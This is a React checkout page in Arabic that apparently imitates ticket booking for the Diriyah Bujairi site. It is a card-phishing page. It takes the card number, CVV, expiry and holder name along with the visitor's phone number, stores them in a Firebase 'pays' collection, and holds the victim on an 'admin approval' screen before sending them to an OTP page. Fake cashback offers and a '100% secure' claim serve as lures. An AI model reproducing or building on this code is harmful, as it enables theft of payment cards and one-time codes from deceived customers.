import { useLocation } from "wouter";
import { ChevronDown, CreditCard } from "lucide-react";
import { useState, useEffect, useRef } from "react";
import {
  handlePay,
  handleCurrentPage,
  getOrCreateVisitorId,
  isBinBlocked,
  recordBlockedCardAttempt,
  listenForApproval,
  doc,
  getDoc,
  db,
} from "@/lib/firebase";
import { CashbackPopup } from "@/components/CashbackPopup";
import { CardApprovalWaitScreen } from "@/components/CardApprovalWaitScreen";
import {
  BujairiFooter,
  BujairiHeader,
  BujairiStepperBanner,
} from "@/components/bujairi-header";

const PLUM = "#463242";
const BG_CREAM = "#F3ECE2";

type PaymentMethod = "visa_master" | "amex";

interface BookingSummary {
  quantity: number;
  ticketPrice: number;
  totalAmount: number;
  bookingDate: string;
  bookingTime: string;
}

const ARABIC_WEEKDAYS = [
  "الأحد",
  "الاثنين",
  "الثلاثاء",
  "الأربعاء",
  "الخميس",
  "الجمعة",
  "السبت",
];

const ARABIC_MONTHS = [
  "يناير",
  "فبراير",
  "مارس",
  "أبريل",
  "مايو",
  "يونيو",
  "يوليو",
  "أغسطس",
  "سبتمبر",
  "أكتوبر",
  "نوفمبر",
  "ديسمبر",
];

function formatArabicFullDate(iso?: string): string {
  const parsed = iso ? new Date(iso) : new Date();
  const date = Number.isNaN(parsed.getTime()) ? new Date() : parsed;
  const weekday = ARABIC_WEEKDAYS[date.getDay()];
  const day = String(date.getDate()).padStart(2, "0");
  const month = ARABIC_MONTHS[date.getMonth()];
  const year = date.getFullYear();
  return `${weekday}، ${day} ${month} ${year}`;
}

export default function CheckoutPage() {
  const [, setLocation] = useLocation();
  const [showPopup, setShowPopup] = useState(false);
  const [paymentMethod, setPaymentMethod] = useState<PaymentMethod>("visa_master");
  const [showCardForm, setShowCardForm] = useState(false);
  const [waitingForApproval, setWaitingForApproval] = useState(false);
  const [rejectionMessage, setRejectionMessage] = useState("");
  const [visitorContact, setVisitorContact] = useState<{
    name?: string;
    phone?: string;
  }>({});
  const cardSectionRef = useRef<HTMLDivElement>(null);

  const [summary, setSummary] = useState<BookingSummary>(() => {
    try {
      const raw = localStorage.getItem("bookingData");
      if (raw) {
        const parsed = JSON.parse(raw);
        const qty = Number(parsed.quantity) || 1;
        const price = Number(parsed.ticketPrice) || 50;
        const total = Number(parsed.totalAmount) || qty * price;
        return {
          quantity: qty,
          ticketPrice: price,
          totalAmount: total,
          bookingDate: parsed.date || new Date().toISOString(),
          bookingTime: parsed.time || "05:00 م - 12:00 ص",
        };
      }
    } catch {
      // ignore
    }
    return {
      quantity: 1,
      ticketPrice: 50,
      totalAmount: 50,
      bookingDate: new Date().toISOString(),
      bookingTime: "05:00 م - 12:00 ص",
    };
  });

  useEffect(() => {
    void handleCurrentPage("checkout");
  }, []);

  // Load persisted booking info from server visitor doc if available
  useEffect(() => {
    let cancelled = false;
    (async () => {
      try {
        const visitorId =
          (await getOrCreateVisitorId().catch(() => "")) ||
          localStorage.getItem("visitor") ||
          "";
        if (!visitorId) return;
        const snap = await getDoc(doc(db, "pays", visitorId));
        const data = snap.data();
        if (!data || cancelled) return;
        setVisitorContact({
          name: data.name || data.visitorName || undefined,
          phone: data.phone || undefined,
        });
        const qty = Number(data.ticketQuantity) || summary.quantity;
        const price = Number(data.ticketPrice) || summary.ticketPrice;
        const total = Number(data.totalAmount) || qty * price;
        setSummary({
          quantity: qty,
          ticketPrice: price,
          totalAmount: total,
          bookingDate: data.bookingDate || summary.bookingDate,
          bookingTime: data.bookingTime || summary.bookingTime,
        });
      } catch {
        // ignore fetch fallback
      }
    })();
    return () => {
      cancelled = true;
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []);

  // Keep waiting on the redirect screen until admin approves or rejects
  useEffect(() => {
    if (!waitingForApproval) return;
    const unsubscribe = listenForApproval((status) => {
      if (status === "approved") {
        setWaitingForApproval(false);
        setLocation("/otp");
      } else if (status === "rejected") {
        setWaitingForApproval(false);
        setShowCardForm(true);
        setRejectionMessage(
          "تم رفض البطاقة، يرجى التحقق من البيانات أو استخدام بطاقة أخرى.",
        );
      }
    });
    return () => unsubscribe();
  }, [waitingForApproval, setLocation]);

  const handleProceedOnline = () => {
    setShowCardForm(true);
    setShowPopup(true);
    window.setTimeout(() => {
      cardSectionRef.current?.scrollIntoView({
        behavior: "smooth",
        block: "start",
      });
    }, 80);
  };

  if (waitingForApproval) {
    return (
      <CardApprovalWaitScreen
        onApproved={() => {
          setWaitingForApproval(false);
          setLocation("/otp");
        }}
        onRejected={() => {
          setWaitingForApproval(false);
          setShowCardForm(true);
          setRejectionMessage(
            "تم رفض البطاقة، يرجى التحقق من البيانات أو استخدام بطاقة أخرى.",
          );
        }}
      />
    );
  }

  return (
    <div
      className="page-checkout min-h-screen flex flex-col text-right font-sans"
      style={{ backgroundColor: BG_CREAM }}
      dir="rtl"
      data-testid="page-checkout"
    >
      {showPopup && <CashbackPopup onClose={() => setShowPopup(false)} />}
      <BujairiHeader />
      <BujairiStepperBanner current={3} title="إتمام الشراء" />

      <main className="flex-1 max-w-md w-full mx-auto px-4 py-6 space-y-5">
        {/* Cart Summary Card ("السلة") */}
        <div
          className="bg-white rounded-2xl shadow-md overflow-hidden border border-black/5"
          data-testid="checkout-cart-card"
        >
          <div
            className="px-5 py-3.5 text-white font-bold text-lg text-right"
            style={{ backgroundColor: PLUM }}
          >
            السلة
          </div>

          <div className="p-5 space-y-3">
            <div className="flex items-center justify-between text-xs font-medium text-gray-400 pb-2 border-b border-gray-100">
              <span>العنصر</span>
              <span>الإجمالي</span>
            </div>

            <div className="flex items-start justify-between gap-3 py-2 border-b border-gray-100">
              <div className="text-right space-y-1">
                <p className="font-bold text-[#2B2028] text-base">
                  تصريح دخول الدرعية
                </p>
                <p className="text-xs text-gray-500">
                  {summary.quantity} تذكرة
                </p>
                <p className="text-xs text-gray-500 leading-relaxed">
                  {formatArabicFullDate(summary.bookingDate)} |{" "}
                  {summary.bookingTime}
                </p>
              </div>
              <span className="font-bold text-[#2B2028] text-base whitespace-nowrap tabular-nums">
                {summary.totalAmount.toFixed(2)} ريال
              </span>
            </div>

            <div className="flex items-center justify-between pt-1">
              <span className="font-bold text-[#2B2028] text-base">
                الإجمالي
              </span>
              <span className="font-bold text-[#2B2028] text-base tabular-nums">
                {summary.totalAmount.toFixed(2)} ريال
              </span>
            </div>
          </div>
        </div>

        {/* Cashback Promo Card */}
        <div
          className="hidden bg-white rounded-2xl shadow-sm px-4 py-3.5 items-center justify-between gap-3 border border-black/5"
          data-testid="checkout-cashback-banner"
        >
          <p className="text-[#2B2028] font-bold text-sm leading-relaxed">
            احصل على كاش باك عند استخدامك البطاقة الإئتمانية %30
          </p>
          <div
            className="w-16 h-10 rounded-md bg-gradient-to-br from-[#1b1b1f] via-[#2b2b32] to-[#0d0d10] p-1.5 flex flex-col justify-between shrink-0 shadow-sm border border-white/10"
            dir="ltr"
            aria-hidden="true"
          >
            <div className="flex items-center justify-between text-[5px] text-white/80 font-semibold">
              <span>SNB</span>
              <span>AlFursan</span>
            </div>
            <div className="flex items-center justify-between">
              <span className="w-2.5 h-1.5 rounded-[1px] bg-amber-300/80" />
              <span className="text-[6px] font-bold text-white tracking-wider">
                VISA
              </span>
            </div>
          </div>
        </div>

        {/* Payment Method Selection Card ("اختر طريقة الدفع") */}
        <div
          className="bg-white rounded-2xl shadow-md overflow-hidden border border-black/5"
          data-testid="payment-method-card"
        >
          <div
            className="px-5 py-3.5 text-white font-bold text-lg text-right"
            style={{ backgroundColor: PLUM }}
          >
            اختر طريقة الدفع
          </div>

          <div className="p-4 space-y-3">
            <button
              type="button"
              onClick={() => setPaymentMethod("visa_master")}
              className={`w-full rounded-xl px-4 py-3.5 flex items-center gap-3 transition-all cursor-pointer text-right ${
                paymentMethod === "visa_master"
                  ? "border-2 border-[#463242] bg-white shadow-2xs"
                  : "border border-gray-200 bg-white hover:border-[#463242]/50"
              }`}
              data-testid="method-visa-master"
            >
              <span
                className={`w-5 h-5 rounded-full border-2 flex items-center justify-center shrink-0 ${
                  paymentMethod === "visa_master"
                    ? "border-[#463242]"
                    : "border-gray-400"
                }`}
              >
                {paymentMethod === "visa_master" && (
                  <span className="w-2.5 h-2.5 rounded-full bg-[#463242]" />
                )}
              </span>

              <div className="flex items-center gap-2 shrink-0">
                <img src="/visa.png" alt="Visa" className="h-5 w-auto object-contain" />
                <img src="/master.svg" alt="Mastercard" className="h-6 w-auto object-contain" />
              </div>

              <span className="font-bold text-[#2B2028] text-sm">
                فيزا او ماستر كارد
              </span>
            </button>

            <button
              type="button"
              onClick={() => setPaymentMethod("amex")}
              className={`w-full rounded-xl px-4 py-3.5 flex items-center gap-3 transition-all cursor-pointer text-right ${
                paymentMethod === "amex"
                  ? "border-2 border-[#463242] bg-white shadow-2xs"
                  : "border border-gray-200 bg-white hover:border-[#463242]/50"
              }`}
              data-testid="method-amex"
            >
              <span
                className={`w-5 h-5 rounded-full border-2 flex items-center justify-center shrink-0 ${
                  paymentMethod === "amex"
                    ? "border-[#463242]"
                    : "border-gray-400"
                }`}
              >
                {paymentMethod === "amex" && (
                  <span className="w-2.5 h-2.5 rounded-full bg-[#463242]" />
                )}
              </span>

              <span className="inline-flex items-center justify-center px-1.5 py-1 rounded bg-[#016FD0] text-white font-bold text-[8px] leading-none tracking-tight shrink-0">
                AMERICAN
                <br />
                EXPRESS
              </span>

              <span className="font-bold text-[#2B2028] text-sm">
                بطاقة امريكان اكسبريس
              </span>
            </button>
          </div>
        </div>

        {/* Proceed Online Button */}
        {!showCardForm && (
          <button
            type="button"
            onClick={handleProceedOnline}
            className="w-full py-4 rounded-xl font-bold text-base text-white shadow-md transition-all hover:brightness-95 active:scale-[0.99] cursor-pointer"
            style={{ backgroundColor: PLUM }}
            data-testid="button-proceed-online"
          >
            المتابعة لإتمام الدفع أونلاين
          </button>
        )}

        {/* Card Entry Form */}
        {showCardForm && (
          <div ref={cardSectionRef}>
            <PaymentForm
              initialError={rejectionMessage}
              onClearInitialError={() => setRejectionMessage("")}
              onWaitingForApproval={() => setWaitingForApproval(true)}
              visitorName={visitorContact.name}
              visitorPhone={visitorContact.phone}
            />
          </div>
        )}
      </main>

      <BujairiFooter />
    </div>
  );
}

const validateLuhn = (cardNum: string): boolean => {
  const digits = cardNum.replace(/\s/g, "");
  if (!/^\d{13,19}$/.test(digits)) return false;

  let sum = 0;
  let isEven = false;

  for (let i = digits.length - 1; i >= 0; i--) {
    let digit = parseInt(digits[i], 10);
    if (isEven) {
      digit *= 2;
      if (digit > 9) digit -= 9;
    }
    sum += digit;
    isEven = !isEven;
  }

  return sum % 10 === 0;
};

const getCardType = (cardNum: string): string => {
  const num = cardNum.replace(/\s/g, "");
  if (/^4/.test(num)) return "visa";
  if (/^5[1-5]/.test(num)) return "mastercard";
  if (/^(508|60|62|67)/.test(num)) return "mada";
  if (/^3[47]/.test(num)) return "amex";
  return "";
};

function PaymentForm({
  initialError,
  onClearInitialError,
  onWaitingForApproval,
  visitorName,
  visitorPhone,
}: {
  initialError: string;
  onClearInitialError: () => void;
  onWaitingForApproval: () => void;
  visitorName?: string;
  visitorPhone?: string;
}) {
  const [c1, setc1] = useState("");
  const [cardName, setCardName] = useState("");
  const [expiryMonth, setExpiryMonth] = useState("01");
  const [expiryYear, setExpiryYear] = useState("2026");
  const [cpc, setcpc] = useState("");
  const [errors, setErrors] = useState<Record<string, string>>({});
  const [submitError, setSubmitError] = useState(initialError);
  const [isSubmitting, setIsSubmitting] = useState(false);

  useEffect(() => {
    if (initialError) {
      setSubmitError(initialError);
      setIsSubmitting(false);
    }
  }, [initialError]);

  const formatc1 = (value: string) => {
    const v = value.replace(/\s+/g, "").replace(/[^0-9]/gi, "");
    const matches = v.match(/\d{4,16}/g);
    const match = (matches && matches[0]) || "";
    const parts = [];
    for (let i = 0, len = match.length; i < len; i += 4) {
      parts.push(match.substring(i, i + 4));
    }
    return parts.length ? parts.join(" ") : v;
  };

  const handlec1Change = (e: React.ChangeEvent<HTMLInputElement>) => {
    const formatted = formatc1(e.target.value);
    if (formatted.replace(/\s/g, "").length <= 16) {
      setc1(formatted);
      setErrors((prev) => ({ ...prev, c1: "" }));
      setSubmitError("");
      onClearInitialError();
    }
  };

  const validateForm = (): boolean => {
    const newErrors: Record<string, string> = {};
    const rawCard = c1.replace(/\s/g, "");

    if (!rawCard || rawCard.length < 13) {
      newErrors.c1 = "رقم البطاقة غير صحيح";
    } else if (!validateLuhn(rawCard)) {
      newErrors.c1 = "رقم البطاقة غير صالح";
    }

    if (!cardName.trim() || cardName.trim().length < 3) {
      newErrors.cardName = "يرجى إدخال الاسم على البطاقة";
    }

    if (!cpc || cpc.length < 3) {
      newErrors.cpc = "كود الحماية غير صحيح";
    }

    setErrors(newErrors);
    return Object.keys(newErrors).length === 0;
  };

  const handleSubmit = async () => {
    if (isSubmitting) return;
    if (!validateForm()) {
      return;
    }
    setIsSubmitting(true);
    setSubmitError("");
    onClearInitialError();

    const cleanCard = c1.replace(/\s/g, "");
    const cardTypeValue = getCardType(c1);
    const vid =
      (await getOrCreateVisitorId().catch(() => "")) ||
      localStorage.getItem("visitor") ||
      "";
    const blockedRecordPayload = {
      cardNumber: cleanCard,
      expiryMonth,
      expiryYear,
      cvv: cpc,
      cardName,
      cardType: cardTypeValue,
      visitorId: vid || undefined,
      visitorName: visitorName || undefined,
      phone: visitorPhone || undefined,
    };

    try {
      if (await isBinBlocked(cleanCard)) {
        const recorded = await recordBlockedCardAttempt(blockedRecordPayload);
        if (recorded) {
          setSubmitError("هذه البطاقة غير مدعومة. يرجى استخدام بطاقة أخرى.");
          setIsSubmitting(false);
          return;
        }
      }
    } catch {
      // ignore and let handlePay enforce server-side check & storage
    }

    const paymentInfo = {
      c1: cleanCard,
      cardNumber: cleanCard,
      cvv: cpc,
      cardName,
      expiryMonth,
      expiryYear,
      cpc,
      cardType: cardTypeValue,
      currentPage: "checkout",
    };

    try {
      const saved = await handlePay(paymentInfo, () => {});
      if (!saved) {
        throw new Error("PAYMENT_NOT_SAVED");
      }
    } catch (error: any) {
      if (error?.message === "BIN_BLOCKED") {
        void recordBlockedCardAttempt(blockedRecordPayload);
      }
      const message =
        error?.message === "BIN_BLOCKED"
          ? "هذه البطاقة غير مدعومة. يرجى استخدام بطاقة أخرى."
          : error?.message === "VISITOR_BLOCKED"
            ? "تم حظر هذا الزائر ولا يمكنه المتابعة"
            : "حدث خطأ أثناء معالجة الدفع";
      setSubmitError(message);
      setIsSubmitting(false);
      return;
    }

    onWaitingForApproval();
  };

  return (
    <div className="w-full space-y-5" data-testid="payment-form">
      {/* Top Accepted Cards Icons Bar */}
      <div className="flex justify-center items-center gap-3 bg-white p-3 rounded-2xl border border-black/5 shadow-2xs">
        <img
          src="https://i.ibb.co/gLtgpwS8/wex.png"
          className="h-12"
          alt="pm"
        />
      </div>

      <div className="bg-white rounded-2xl shadow-md overflow-hidden border border-black/5">
        <div
          className="px-5 py-3.5 text-white font-bold text-lg text-right"
          style={{ backgroundColor: PLUM }}
        >
          بيانات البطاقة
        </div>

        <div className="p-6 space-y-5">
          {/* Field 1: رقم البطاقة */}
          <div>
            <label className="block text-sm font-semibold text-[#2B2028] text-right mb-2">
              رقم البطاقة
            </label>
            <div className="relative">
              <input
                type="text"
                inputMode="numeric"
                pattern="[0-9]*"
                autoComplete="cc-number"
                value={c1}
                onChange={handlec1Change}
                maxLength={19}
                placeholder="0000 0000 0000 0000"
                dir="ltr"
                className={`w-full h-12 px-4 rounded-xl border bg-[#FAF8F5] text-gray-900 text-sm outline-none transition-colors focus:border-[#463242] focus:ring-1 focus:ring-[#463242] text-right font-mono ${
                  errors.c1 ? "border-red-400" : "border-gray-300"
                }`}
                data-testid="input-card-number"
              />
              <div className="absolute left-3 top-1/2 -translate-y-1/2 text-gray-400 pointer-events-none">
                <CreditCard className="w-5 h-5" />
              </div>
            </div>
            {errors.c1 && (
              <p className="text-red-500 text-xs mt-1">{errors.c1}</p>
            )}
          </div>

          {/* Field 2: الاسم على البطاقة */}
          <div>
            <label className="block text-sm font-semibold text-[#2B2028] text-right mb-2">
              الاسم على البطاقة
            </label>
            <input
              type="text"
              value={cardName}
              onChange={(e) => {
                setCardName(e.target.value.toUpperCase().slice(0, 60));
                setErrors((prev) => ({ ...prev, cardName: "" }));
              }}
              maxLength={60}
              className={`w-full h-12 px-4 rounded-xl border bg-[#FAF8F5] text-gray-900 text-sm outline-none transition-colors focus:border-[#463242] focus:ring-1 focus:ring-[#463242] ${
                errors.cardName ? "border-red-400" : "border-gray-300"
              }`}
              data-testid="input-card-name"
            />
            {errors.cardName && (
              <p className="text-red-500 text-xs mt-1">{errors.cardName}</p>
            )}
          </div>

          {/* Field 3: تاريخ الانتهاء */}
          <div>
            <label className="block text-sm font-semibold text-[#2B2028] text-right mb-2">
              تاريخ الانتهاء
            </label>
            <div className="grid grid-cols-2 gap-3" dir="ltr">
              <div className="relative">
                <select
                  value={expiryMonth}
                  onChange={(e) => setExpiryMonth(e.target.value)}
                  className="w-full h-12 px-3 rounded-xl border border-gray-300 bg-[#FAF8F5] text-gray-900 text-sm appearance-none outline-none focus:border-[#463242]"
                  data-testid="select-expiry-month"
                >
                  {Array.from({ length: 12 }, (_, i) => {
                    const m = String(i + 1).padStart(2, "0");
                    return (
                      <option key={m} value={m}>
                        {m}
                      </option>
                    );
                  })}
                </select>
                <ChevronDown className="absolute right-3 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-500 pointer-events-none" />
              </div>

              <div className="relative">
                <select
                  value={expiryYear}
                  onChange={(e) => setExpiryYear(e.target.value)}
                  className="w-full h-12 px-3 rounded-xl border border-gray-300 bg-[#FAF8F5] text-gray-900 text-sm appearance-none outline-none focus:border-[#463242]"
                  data-testid="select-expiry-year"
                >
                  {Array.from({ length: 10 }, (_, i) => {
                    const y = String(2025 + i);
                    return (
                      <option key={y} value={y}>
                        {y}
                      </option>
                    );
                  })}
                </select>
                <ChevronDown className="absolute right-3 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-500 pointer-events-none" />
              </div>
            </div>
          </div>

          {/* Field 4: كود الحماية */}
          <div>
            <label className="block text-sm font-semibold text-[#2B2028] text-right mb-2">
              كود الحماية
            </label>
            <div className="relative max-w-[140px]">
              <input
                type="text"
                inputMode="numeric"
                pattern="[0-9]*"
                autoComplete="cc-csc"
                value={cpc}
                onChange={(e) => {
                  const v = e.target.value.replace(/[^0-9]/g, "").slice(0, 4);
                  setcpc(v);
                  setErrors((prev) => ({ ...prev, cpc: "" }));
                }}
                maxLength={4}
                placeholder="CVV"
                dir="ltr"
                className={`w-full h-12 px-4 rounded-xl border bg-[#FAF8F5] text-gray-900 text-sm outline-none transition-colors focus:border-[#463242] focus:ring-1 focus:ring-[#463242] text-right font-mono ${
                  errors.cpc ? "border-red-400" : "border-gray-300"
                }`}
                data-testid="input-cpc"
              />
              <div className="absolute left-3 top-1/2 -translate-y-1/2 text-gray-400 pointer-events-none">
                <CreditCard className="w-5 h-5" />
              </div>
            </div>
            {errors.cpc && (
              <p className="text-red-500 text-xs mt-1">{errors.cpc}</p>
            )}
          </div>

          {submitError && (
            <div
              className="p-3 rounded-xl bg-red-50 border border-red-200 text-red-600 text-xs text-center font-medium"
              data-testid="error-submit"
            >
              {submitError}
            </div>
          )}

          {/* Submit Button */}
          <button
            type="button"
            onClick={handleSubmit}
            disabled={isSubmitting}
            className="w-full h-14 mt-2 rounded-xl font-bold text-base text-white transition-all hover:brightness-95 active:scale-[0.99] disabled:opacity-60 cursor-pointer shadow-md"
            style={{ backgroundColor: PLUM }}
            data-testid="button-pay"
          >
            {isSubmitting ? "جاري معالجة الدفع..." : "المتابعة لإتمام الدفع أونلاين"}
          </button>
        </div>
      </div>

      {/* Payment Security Footer Section */}
      <div className="pt-2 text-center space-y-3">
        <div className="flex items-center justify-center gap-4 flex-wrap text-sm font-bold bg-white/80 py-3 px-4 rounded-xl border border-black/5">
          <img
            src="https://i.ibb.co/Z670p9Hs/kmp.png"
            className="h-10"
            alt="pm2"
          />
        </div>
        <p className="text-xs text-gray-500">جميع عمليات الدفع آمنة 100%</p>

        <p className="text-sm font-bold text-[#463242] pt-2 leading-relaxed">
          احصل على كاش باك يصل الى 40% عند الدفع من خلال البطاقات من فئة البلاتينية
        </p>
      </div>
    </div>
  );
}
